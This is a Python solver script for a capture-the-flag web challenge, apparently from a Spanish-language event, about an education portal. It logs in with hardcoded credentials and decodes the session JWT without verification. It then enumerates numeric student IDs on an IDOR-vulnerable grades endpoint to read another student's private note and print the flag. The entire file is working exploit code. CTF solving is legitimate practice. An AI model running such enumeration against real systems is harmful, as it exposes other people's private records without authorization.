#!/usr/bin/env python3
"""Reto 1 — EduLab: Las notas de Manuel.

IDOR on GET /api/grades/{id}: the handler authenticates the caller but never
checks that the requested student ID matches the JWT's `sub` claim.

Flow:
  1. Log in, decode the session JWT -> own student ID.
  2. Enumerate nearby numeric IDs to locate Manuel.
  3. Read his "Seguridad Operacional" record and print the flag.

Stdlib only. Exit 0 and prints the flag on success.
"""

import base64
import json
import sys
import urllib.error
import urllib.request
from http.cookiejar import CookieJar

BASE = "http://chals.tropicalhunters.com:9015"
USERNAME = "ana"
PASSWORD = "VPJPW5HAYuAUP8uf"
TARGET_NAME = "manuel"
COURSE = "seguridad operacional"
SWEEP_RANGE = range(990, 1030)


def request(opener, path, data=None):
    """Perform a request, returning (status, parsed_json_or_None)."""
    body = None
    headers = {}
    if data is not None:
        body = json.dumps(data).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=body, headers=headers)
    try:
        with opener.open(req, timeout=15) as resp:
            status, payload = resp.status, resp.read()
    except urllib.error.HTTPError as err:
        status, payload = err.code, err.read()
    try:
        return status, json.loads(payload)
    except (ValueError, UnicodeDecodeError):
        return status, None


def decode_jwt_payload(token):
    """Decode the payload segment of a JWT without verifying the signature."""
    segment = token.split(".")[1]
    segment += "=" * (-len(segment) % 4)
    return json.loads(base64.urlsafe_b64decode(segment))


def main():
    jar = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    # 1. Authenticate.
    status, login = request(
        opener, "/api/auth/login", {"username": USERNAME, "password": PASSWORD}
    )
    if status != 200 or not login or not login.get("ok"):
        print(f"login failed: HTTP {status} {login}", file=sys.stderr)
        return 1

    token = next((c.value for c in jar if c.name == "edulab_token"), None)
    if not token:
        print("no edulab_token cookie returned", file=sys.stderr)
        return 1
    own_id = decode_jwt_payload(token)["sub"]
    print(f"[+] logged in as {USERNAME}, student id {own_id}")

    # 2. Enumerate IDs to find Manuel.
    target_id = None
    for sid in SWEEP_RANGE:
        if str(sid) == own_id:
            continue
        status, data = request(opener, f"/api/grades/{sid}")
        if status != 200 or not data:
            continue
        name = (data.get("student") or {}).get("name", "")
        print(f"    {sid} -> {name or '?'}")
        if name and name != "?" and TARGET_NAME in name.lower():
            target_id = str(sid)
            print(f"[+] found {name} at id {target_id}")
            break

    if target_id is None:
        print("target student not found in sweep range", file=sys.stderr)
        return 1

    # 3. Read the private note.
    _, data = request(opener, f"/api/grades/{target_id}")
    for grade in data.get("grades", []):
        if COURSE in grade.get("course", "").lower():
            note = grade.get("note", "")
            print(f"[+] {grade['course']} ({grade['score']}): {note}")
            flag = note.split("Nota privada:", 1)[-1].strip() if "Nota privada:" in note else None
            if flag:
                print(flag)
                return 0
            print("course record found but no flag in note", file=sys.stderr)
            return 1

    print("target course not found", file=sys.stderr)
    return 1


if __name__ == "__main__":
    sys.exit(main())
